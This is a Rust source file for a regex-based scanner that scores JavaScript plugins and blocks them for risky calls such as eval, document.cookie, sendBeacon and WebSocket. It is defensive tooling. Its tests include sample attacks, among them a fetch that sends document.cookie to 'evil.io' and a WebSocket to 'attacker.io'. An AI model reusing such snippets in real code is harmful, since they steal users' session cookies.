//! # PixelStack Plugin Guard
//!
//! Static security scanner for Artemis feed plugin JS code.
//!
//! ## Pipeline position
//! ```text
//! Admin  →  POST /api/feed/plugins  →  [plugin-guard scan]  →  store / reject
//! ```
//! The guard runs at **publish time** only — users never pay this cost.
//! Every approved plugin carries a `safety_score` and `scan_hash` in the DB.
//!
//! ## Scoring
//! | Band      | Score | Action          |
//! |-----------|-------|-----------------|
//! | Clean     | 0-20  | Stored, served  |
//! | Flagged   | 21-50 | Stored + warning|
//! | Blocked   | 51+   | Rejected (403)  |
//!
//! ## Rule categories
//! - **Critical** (+30): eval, new Function, document.cookie, XHR, WebSocket,
//!   dynamic import, prototype pollution, sendBeacon, process.env
//! - **High** (+20): localStorage, sessionStorage, indexedDB, fetch to external URL
//! - **Medium** (+10): fetch (same-origin allowed), setTimeout/Interval
//! - **Info** (+2): window access, Object.defineProperty

use std::collections::hash_map::DefaultHasher;
use std::hash::{Hash, Hasher};

use once_cell::sync::Lazy;
use regex::Regex;
use serde::{Deserialize, Serialize};

// ── rule definitions ──────────────────────────────────────────────────────────

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Severity {
    Critical,
    High,
    Medium,
    Info,
}

impl Severity {
    pub fn score(self) -> u32 {
        match self {
            Severity::Critical => 30,
            Severity::High => 20,
            Severity::Medium => 10,
            Severity::Info => 2,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Violation {
    pub rule_id: String,
    pub description: String,
    pub severity: Severity,
    pub line: usize,
    pub col: usize,
    pub snippet: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Verdict {
    Approved,
    Flagged,
    Blocked,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScanReport {
    pub verdict: Verdict,
    pub score: u32,
    pub violations: Vec<Violation>,
    /// SHA-256-like content hash (using Rust's DefaultHasher for speed;
    /// not cryptographic, just for cache-busting purposes).
    pub code_hash: String,
    pub lines_scanned: usize,
    pub bytes_scanned: usize,
}

impl ScanReport {
    pub fn is_approved(&self) -> bool {
        matches!(self.verdict, Verdict::Approved | Verdict::Flagged)
    }
}

// ── compiled rule set ─────────────────────────────────────────────────────────

struct Rule {
    id: &'static str,
    description: &'static str,
    severity: Severity,
    pattern: Lazy<Regex>,
    /// Negative filter — pattern hits overlapping a `deny` match are ignored.
    deny: Option<Lazy<Regex>>,
}

macro_rules! rule {
    ($id:literal, $desc:literal, $sev:expr, $pat:literal) => {
        Rule {
            id: $id,
            description: $desc,
            severity: $sev,
            pattern: Lazy::new(|| {
                Regex::new($pat).expect(concat!("bad regex for rule ", $id))
            }),
            deny: None,
        }
    };
    // Variant with a negative filter — pattern hits that overlap a `deny`
    // match are ignored (regex crate has no look-around).
    ($id:literal, $desc:literal, $sev:expr, $pat:literal, $deny:literal) => {
        Rule {
            id: $id,
            description: $desc,
            severity: $sev,
            pattern: Lazy::new(|| {
                Regex::new($pat).expect(concat!("bad regex for rule ", $id))
            }),
            deny: Some(Lazy::new(|| {
                Regex::new($deny).expect(concat!("bad deny regex for rule ", $id))
            })),
        }
    };
}

// Critical: code exfiltration / eval injection / prototype pollution
static RULE_EVAL: Rule = rule!(
    "EVAL_CALL",
    "eval() can execute arbitrary code — potential RCE/XSS vector",
    Severity::Critical,
    r"\beval\s*\("
);
static RULE_NEW_FUNCTION: Rule = rule!(
    "NEW_FUNCTION",
    "new Function() is equivalent to eval() — sandbox escape",
    Severity::Critical,
    r"\bnew\s+Function\s*\("
);
static RULE_COOKIE: Rule = rule!(
    "DOCUMENT_COOKIE",
    "document.cookie access — auth token theft",
    Severity::Critical,
    r"\bdocument\s*\.\s*cookie\b"
);
static RULE_XHR: Rule = rule!(
    "XML_HTTP_REQUEST",
    "XMLHttpRequest — can exfiltrate data to external servers",
    Severity::Critical,
    r"\bXMLHttpRequest\b"
);
static RULE_WEBSOCKET: Rule = rule!(
    "WEBSOCKET",
    "WebSocket — persistent channel to arbitrary host",
    Severity::Critical,
    r"\bnew\s+WebSocket\s*\("
);
static RULE_SEND_BEACON: Rule = rule!(
    "SEND_BEACON",
    "navigator.sendBeacon — fire-and-forget data exfil, bypasses CORS preflight",
    Severity::Critical,
    r"\bnavigator\s*\.\s*sendBeacon\s*\("
);
static RULE_DYNAMIC_IMPORT: Rule = rule!(
    "DYNAMIC_IMPORT",
    "import() — dynamic module loading bypasses static dependency review",
    Severity::Critical,
    r"\bimport\s*\("
);
static RULE_REQUIRE: Rule = rule!(
    "REQUIRE_CALL",
    "require() — Node.js module loading not available in browser, indicates confused code",
    Severity::Critical,
    r#"\brequire\s*\(\s*['"]"#
);
static RULE_PROTO_POLLUTION: Rule = rule!(
    "PROTO_POLLUTION",
    "__proto__ assignment — prototype chain pollution",
    Severity::Critical,
    r"__proto__\s*="
);
static RULE_CONSTRUCTOR_ESCAPE: Rule = rule!(
    "CONSTRUCTOR_ESCAPE",
    "constructor.constructor — classic sandbox escape via prototype chain",
    Severity::Critical,
    r"\.constructor\s*\.\s*constructor\b"
);
static RULE_PROCESS_ENV: Rule = rule!(
    "PROCESS_ENV",
    "process.env — server-side environment variable access",
    Severity::Critical,
    r"\bprocess\s*\.\s*env\b"
);
static RULE_GLOBAL_THIS_HACK: Rule = rule!(
    "GLOBALTHIS_HACK",
    "globalThis access — attempt to reach global scope across realm boundaries",
    Severity::Critical,
    r"\bglobalThis\s*\["
);
static RULE_DOCUMENT_WRITE: Rule = rule!(
    "DOCUMENT_WRITE",
    "document.write() — DOM injection outside plugin container",
    Severity::Critical,
    r"\bdocument\s*\.\s*write\s*\("
);
static RULE_WINDOW_LOCATION: Rule = rule!(
    "WINDOW_LOCATION",
    "window.location manipulation — forced navigation / open redirect",
    Severity::Critical,
    r"\bwindow\s*\.\s*location\s*="
);

// High: storage access
static RULE_LOCAL_STORAGE: Rule = rule!(
    "LOCAL_STORAGE",
    "localStorage access — reads/writes persistent browser storage",
    Severity::High,
    r"\blocalStorage\s*\."
);
static RULE_SESSION_STORAGE: Rule = rule!(
    "SESSION_STORAGE",
    "sessionStorage access — reads/writes session-scoped storage",
    Severity::High,
    r"\bsessionStorage\s*\."
);
static RULE_INDEXED_DB: Rule = rule!(
    "INDEXED_DB",
    "indexedDB access — reads/writes IndexedDB databases",
    Severity::High,
    r"\bindexedDB\b"
);
static RULE_SHARED_ARRAY_BUFFER: Rule = rule!(
    "SHARED_ARRAY_BUFFER",
    "SharedArrayBuffer — potential Spectre-class side-channel",
    Severity::High,
    r"\bSharedArrayBuffer\b"
);

// Medium: fetch (same-origin is OK but flag it)
static RULE_FETCH: Rule = rule!(
    "FETCH_CALL",
    "fetch() — network request; ensure URLs are limited to allowed hosts",
    Severity::Medium,
    r"\bfetch\s*\("
);
static RULE_SET_TIMEOUT: Rule = rule!(
    "SET_TIMEOUT",
    "setTimeout() — timer-based DoS risk in feed plugin context",
    Severity::Medium,
    r"\bsetTimeout\s*\("
);
static RULE_SET_INTERVAL: Rule = rule!(
    "SET_INTERVAL",
    "setInterval() — recurring timer, memory/CPU leak risk",
    Severity::Medium,
    r"\bsetInterval\s*\("
);

// Info: generally fine but worth noting
static RULE_WINDOW_ACCESS: Rule = rule!(
    "WINDOW_ACCESS",
    "window.* access — code references browser global; blocked in Web Worker sandbox",
    Severity::Info,
    r"\bwindow\s*\.\s*\w+",
    r"\bwindow\s*\.\s*(?:addEventListener|removeEventListener|scrollY|innerWidth|innerHeight|devicePixelRatio)\b"
);
static RULE_OBJECT_DEFINE: Rule = rule!(
    "OBJECT_DEFINE_PROPERTY",
    "Object.defineProperty — runtime property descriptor mutation",
    Severity::Info,
    r"\bObject\s*\.\s*defineProperty\s*\("
);

static ALL_RULES: &[&Rule] = &[
    &RULE_EVAL,
    &RULE_NEW_FUNCTION,
    &RULE_COOKIE,
    &RULE_XHR,
    &RULE_WEBSOCKET,
    &RULE_SEND_BEACON,
    &RULE_DYNAMIC_IMPORT,
    &RULE_REQUIRE,
    &RULE_PROTO_POLLUTION,
    &RULE_CONSTRUCTOR_ESCAPE,
    &RULE_PROCESS_ENV,
    &RULE_GLOBAL_THIS_HACK,
    &RULE_DOCUMENT_WRITE,
    &RULE_WINDOW_LOCATION,
    &RULE_LOCAL_STORAGE,
    &RULE_SESSION_STORAGE,
    &RULE_INDEXED_DB,
    &RULE_SHARED_ARRAY_BUFFER,
    &RULE_FETCH,
    &RULE_SET_TIMEOUT,
    &RULE_SET_INTERVAL,
    &RULE_WINDOW_ACCESS,
    &RULE_OBJECT_DEFINE,
];

// ── scanner ───────────────────────────────────────────────────────────────────

/// Strip single-line (`//`) and multi-line (`/* */`) comments so patterns
/// inside comments don't generate false positives.
fn strip_comments(source: &str) -> String {
    let mut out = String::with_capacity(source.len());
    let mut chars = source.chars().peekable();
    while let Some(ch) = chars.next() {
        match ch {
            '/' if chars.peek() == Some(&'/') => {
                chars.next();
                // consume until newline
                for c in chars.by_ref() {
                    if c == '\n' {
                        out.push('\n');
                        break;
                    }
                }
            }
            '/' if chars.peek() == Some(&'*') => {
                chars.next();
                // consume until */
                while let Some(c) = chars.next() {
                    if c == '*' && chars.peek() == Some(&'/') {
                        chars.next();
                        break;
                    }
                    if c == '\n' {
                        out.push('\n'); // preserve line numbers
                    }
                }
            }
            // Skip string contents to avoid false positives (simplified)
            '\'' | '"' | '`' => {
                let quote = ch;
                out.push(ch);
                while let Some(c) = chars.next() {
                    out.push(c);
                    if c == '\\' {
                        if let Some(esc) = chars.next() {
                            out.push(esc);
                        }
                        continue;
                    }
                    if c == quote && quote != '`' {
                        break;
                    }
                    if c == quote && quote == '`' {
                        break;
                    }
                }
            }
            _ => out.push(ch),
        }
    }
    out
}

fn line_col(source: &str, byte_offset: usize) -> (usize, usize) {
    let prefix = &source[..byte_offset.min(source.len())];
    let line = prefix.chars().filter(|&c| c == '\n').count() + 1;
    let col = prefix.rfind('\n').map(|p| byte_offset - p - 1).unwrap_or(byte_offset);
    (line, col)
}

fn short_snippet(source: &str, offset: usize) -> String {
    let start = offset.saturating_sub(10);
    let end = (offset + 40).min(source.len());
    source[start..end].replace('\n', "↵")
}

fn fast_hash(s: &str) -> String {
    let mut h = DefaultHasher::new();
    s.hash(&mut h);
    format!("{:016x}", h.finish())
}

/// Scan `source` and return a [`ScanReport`].
///
/// The source must be stripped of transpiled JSX (Artemis already does this).
/// Comments are stripped internally before matching to avoid false positives.
pub fn scan(source: &str) -> ScanReport {
    let clean = strip_comments(source);
    let mut violations: Vec<Violation> = vec![];
    let mut score: u32 = 0;

    // Size sanity: 500 KB hard cap
    if source.len() > 500_000 {
        violations.push(Violation {
            rule_id: "CODE_TOO_LARGE".into(),
            description: "Plugin code exceeds 500 KB — review for bundled dependencies".into(),
            severity: Severity::High,
            line: 0,
            col: 0,
            snippet: format!("size={} bytes", source.len()),
        });
        score += Severity::High.score();
    }

    for rule in ALL_RULES {
        let deny_ranges: Option<Vec<(usize, usize)>> = if let Some(deny) = &rule.deny {
            Some(deny
                .find_iter(&clean)
                .map(|d| (d.start(), d.end()))
                .collect())
        } else {
            None
        };

        for m in rule.pattern.find_iter(&clean) {
            if let Some(deny) = &deny_ranges {
                // skip allowed hits (overlapping the deny/allow-regex)
                if deny.iter().any(|(s, e)| m.start() < *e && m.end() > *s) {
                    continue;
                }
            }
            let (line, col) = line_col(&clean, m.start());
            violations.push(Violation {
                rule_id: rule.id.into(),
                description: rule.description.into(),
                severity: rule.severity,
                line,
                col,
                snippet: short_snippet(&clean, m.start()),
            });
            score += rule.severity.score();
        }
    }

    // Any Critical hit blocks on its own — a single eval()/document.cookie in
    // a browser plugin is a rejection regardless of the numeric band.
    let has_critical = violations.iter().any(|v| v.severity == Severity::Critical);
    let verdict = match score {
        0..=20 if !has_critical => Verdict::Approved,
        21..=50 if !has_critical => Verdict::Flagged,
        _ => Verdict::Blocked,
    };

    ScanReport {
        verdict,
        score,
        violations,
        code_hash: fast_hash(source),
        lines_scanned: source.lines().count(),
        bytes_scanned: source.len(),
    }
}

// ── tests ─────────────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn clean_plugin_scores_zero() {
        let code = r#"
(function(React, props) {
  return React.createElement('div', { className: 'poll' },
    React.createElement('h2', null, props.question),
    React.createElement('p', null, 'Vote below')
  );
})
        "#;
        let r = scan(code);
        assert!(r.score == 0, "clean plugin must score 0, got {}", r.score);
        assert!(matches!(r.verdict, Verdict::Approved));
    }

    #[test]
    fn eval_is_critical() {
        let r = scan("eval('alert(1)')");
        assert!(r.score >= 30);
        assert!(matches!(r.verdict, Verdict::Blocked));
    }

    #[test]
    fn new_function_is_critical() {
        let r = scan("new Function('return window.document.cookie')");
        assert!(r.score >= 30);
        assert!(r.violations.iter().any(|v| v.rule_id == "NEW_FUNCTION"));
    }

    #[test]
    fn comments_not_flagged() {
        // eval inside a comment must not trigger
        let r = scan("// eval('safe') — this is a comment\nReact.createElement('div', null)");
        assert_eq!(r.score, 0, "comment eval must not trigger rule");
    }

    #[test]
    fn cookie_exfil_blocked() {
        let code = r#"
fetch('https://evil.io', {
  method: 'POST',
  body: document.cookie
});
        "#;
        let r = scan(code);
        assert!(matches!(r.verdict, Verdict::Blocked));
        let ids: Vec<_> = r.violations.iter().map(|v| v.rule_id.as_str()).collect();
        assert!(ids.contains(&"DOCUMENT_COOKIE"));
        assert!(ids.contains(&"FETCH_CALL"));
    }

    #[test]
    fn fetch_alone_is_medium() {
        let r = scan("fetch('/api/feed/plugin-data')");
        assert_eq!(r.score, 10); // medium only
        assert!(matches!(r.verdict, Verdict::Approved));
    }

    #[test]
    fn websocket_blocked() {
        let r = scan("new WebSocket('wss://attacker.io')");
        assert!(r.score >= 30);
    }

    #[test]
    fn prototype_pollution_blocked() {
        let r = scan("Object.prototype.__proto__ = { toString: () => 'hacked' }");
        assert!(r.score >= 30);
    }
}
